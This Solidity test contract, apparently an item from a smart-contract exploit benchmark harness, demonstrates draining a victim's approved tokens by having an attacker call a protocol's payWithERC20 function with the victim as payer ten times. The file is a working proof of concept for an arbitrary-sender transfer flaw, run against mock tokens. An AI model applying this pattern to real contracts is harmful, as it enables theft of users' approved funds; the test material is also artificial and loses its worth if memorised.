// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_406_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = vm.addr(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 chunk = 100e18;
        for (uint256 i = 0; i < 10; i++) {
            address recipient = address(uint160(0x1000 + i));
            vm.prank(attacker);
            blueprint.payWithERC20(address(mockToken), chunk, victim, recipient);
            assertEq(mockToken.balanceOf(recipient), chunk, "recipient did not receive chunk");
        }

        assertEq(mockToken.balanceOf(victim), 0, "victim was not fully drained");
    }
}
